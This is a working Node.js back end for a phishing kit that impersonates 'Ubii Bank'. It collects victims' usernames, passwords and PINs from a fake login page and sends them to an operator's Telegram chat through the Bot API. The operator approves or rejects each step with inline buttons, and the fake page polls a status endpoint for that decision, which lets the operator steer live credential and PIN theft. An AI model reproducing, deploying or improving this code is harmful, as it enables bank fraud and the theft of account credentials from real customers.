const http = require('http');
const https = require('https');
const fs = require('fs');
const path = require('path');
const url = require('url');

// REPLIT FIX: Replit asigna un puerto mediante process.env.PORT, si no existe usa el 3000
const PORT = process.env.PORT || 5000;

// Telegram config — leído desde config.php
const configRaw = fs.readFileSync(path.join(__dirname, 'config.php'), 'utf8');
const TG_TOKEN  = (configRaw.match(/'token'\s*=>\s*'([^']+)'/) || [])[1] || '';
const TG_CHAT   = (configRaw.match(/'chat_id'\s*=>\s*'([^']+)'/) || [])[1] || '';

// Almacén en memoria para los estados de las sesiones y mensajes
const sessions = {};    
const messageUsers = {}; 

const mimeTypes = {
  '.html': 'text/html',
  '.css': 'text/css',
  '.js': 'application/javascript',
  '.png': 'image/png',
  '.jpg': 'image/jpeg',
  '.svg': 'image/svg+xml',
  '.ico': 'image/x-icon',
};

function sendTelegram(text, usuario, callback) {
  const payload = {
    chat_id: TG_CHAT,
    text: text,
    parse_mode: 'HTML',
    reply_markup: {
      inline_keyboard: [
        [
          { text: "✅ Sí", callback_data: "si" },
          { text: "❌ No", callback_data: "no" }
        ]
      ]
    }
  };

  const body = JSON.stringify(payload);
  const options = {
    hostname: 'api.telegram.org',
    path: `/bot${TG_TOKEN}/sendMessage`,
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      'Content-Length': Buffer.byteLength(body),
    },
  };

  const req = https.request(options, (res) => {
    let data = '';
    res.on('data', chunk => data += chunk);
    res.on('end', () => {
      try {
        const json = JSON.parse(data);
        if (json.ok && json.result && json.result.message_id) {
          messageUsers[json.result.message_id] = usuario;
          console.log(`[TELEGRAM] Mensaje enviado OK. ID: ${json.result.message_id} asociado al usuario: "${usuario}"`);
        }
      } catch (e) {}
      if (callback) callback();
    });
  });
  req.on('error', (e) => {
    console.log(`[TELEGRAM ERROR] No se pudo enviar el mensaje:`, e.message);
    if (callback) callback();
  });
  req.write(body);
  req.end();
}

function removeButtons(chat_id, message_id) {
  if (!chat_id || !message_id) return;

  const body = JSON.stringify({
    chat_id: chat_id,
    message_id: message_id,
    reply_markup: { inline_keyboard: [] }
  });

  const options = {
    hostname: 'api.telegram.org',
    path: `/bot${TG_TOKEN}/editMessageReplyMarkup`,
    method: 'POST',
    headers: {
      'Content-Type': 'application/json',
      'Content-Length': Buffer.byteLength(body),
    },
  };

  const req = https.request(options, (res) => { res.resume(); });
  req.on('error', (e) => {});
  req.write(body);
  req.end();
}

function readBody(req) {
  return new Promise((resolve) => {
    let data = '';
    req.on('data', chunk => { data += chunk; });
    req.on('end', () => {
      try { resolve(JSON.parse(data)); }
      catch { resolve({}); }
    });
  });
}

http.createServer(async (req, res) => {
  const parsedUrl = url.parse(req.url, true);

  if (req.method === 'POST' && parsedUrl.pathname === '/send') {
    const payload = await readBody(req);
    const { tipo, usuario, contrasena, pin } = payload;
    const targetUser = usuario || 'Desconocido';

    // Establecemos el estado como pendiente para que /check-status responda correctamente
    sessions[targetUser] = 'pending';
    console.log(`[REGISTRO] Usuario "${targetUser}" en paso [${tipo}] marcado como 'pending'`);

    let msg = '';
    if (tipo === 'login') {
      msg = `🏦 <b>Ubii Bank — Login</b>\n👤 Usuario: <code>${targetUser}</code>\n🔑 Contraseña: <code>${contrasena || '-'}</code>`;
    } else if (tipo === 'pin') {
      msg = `🏦 <b>Ubii Bank — PIN</b>\n👤 Usuario: <code>${targetUser}</code>\n🔢 PIN: <code>${pin || '-'}</code>`;
    } else if (tipo === 'correo') {
      msg = `🏦 <b>Ubii Bank — Correo</b>\n👤 Usuario: <code>${targetUser}</code>\n📧 Estado: <code>Esperando confirmación</code>`;
    }

    sendTelegram(msg, targetUser, () => {
      res.writeHead(200, { 'Content-Type': 'application/json' });
      res.end(JSON.stringify({ ok: true }));
    });
    return;
  }

  if (req.method === 'GET' && parsedUrl.pathname === '/check-status') {
    const user = parsedUrl.query.usuario;

    let status = 'pending';
    if (user && sessions[user]) {
      status = sessions[user];
    } else {
      const keys = Object.keys(sessions);
      if (keys.length > 0) {
        status = sessions[keys[keys.length - 1]];
      }
    }

    console.log(`[CHECK-STATUS] Usuario consultado: "${user}" | Estado devuelto: "${status}" | Sesiones:`, sessions);

    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ status }));
    return;
  }

  if (req.method === 'POST' && parsedUrl.pathname === '/telegram-webhook') {
    const update = await readBody(req);
    if (update.callback_query) {
      const callbackQuery = update.callback_query;
      const data = callbackQuery.data; 
      const messageId = callbackQuery.message.message_id;
      const chatId = callbackQuery.message.chat.id;

      console.log(`[WEBHOOK] Clic recibido en Telegram. Botón: "${data}", MessageID: ${messageId}`);

      removeButtons(chatId, messageId);

      let targetUser = messageUsers[messageId];

      if (!targetUser) {
        targetUser = Object.keys(sessions).find(u => sessions[u] === 'pending');
        console.log(`[WEBHOOK] Mapeo exacto no hallado. Usando Plan B -> Usuario: "${targetUser}"`);
      }

      if (targetUser) {
        if (data === 'si') {
          sessions[targetUser] = 'approved';
          console.log(`[ACCIÓN] Usuario "${targetUser}" APROBADO.`);
        } else {
          sessions[targetUser] = 'rejected';
          console.log(`[ACCIÓN] Usuario "${targetUser}" RECHAZADO.`);
        }
      } else {
        console.log(`[ADVERTENCIA] No se pudo vincular el clic de Telegram a ningún usuario.`);
      }

      const answerBody = JSON.stringify({ callback_query_id: callbackQuery.id, text: "Acción procesada" });
      const ansReq = https.request({
        hostname: 'api.telegram.org',
        path: `/bot${TG_TOKEN}/answerCallbackQuery`,
        method: 'POST',
        headers: { 'Content-Type': 'application/json', 'Content-Length': Buffer.byteLength(answerBody) }
      }, r => r.resume());
      ansReq.write(answerBody);
      ansReq.end();
    }
    res.writeHead(200, { 'Content-Type': 'application/json' });
    res.end(JSON.stringify({ ok: true }));
    return;
  }

  /* ── Archivos Estáticos / Healthcheck ── */
  let filePath = path.join(__dirname, parsedUrl.pathname === '/' ? 'index.html' : parsedUrl.pathname);

  fs.stat(filePath, (err, stats) => {
    if (err || stats.isDirectory()) {
      res.writeHead(200, { 'Content-Type': 'text/plain' });
      res.end('Ubii Bank Server Active');
      return;
    }

    const ext = path.extname(filePath);
    const contentType = mimeTypes[ext] || 'text/plain';

    fs.readFile(filePath, (err, data) => {
      if (err) {
        res.writeHead(404);
        res.end('Not found');
        return;
      }
      res.writeHead(200, { 'Content-Type': contentType });
      res.end(data);
    });
  });

}).listen(PORT, '0.0.0.0', () => {
  console.log(`Ubii Bank app running on port ${PORT}`);
});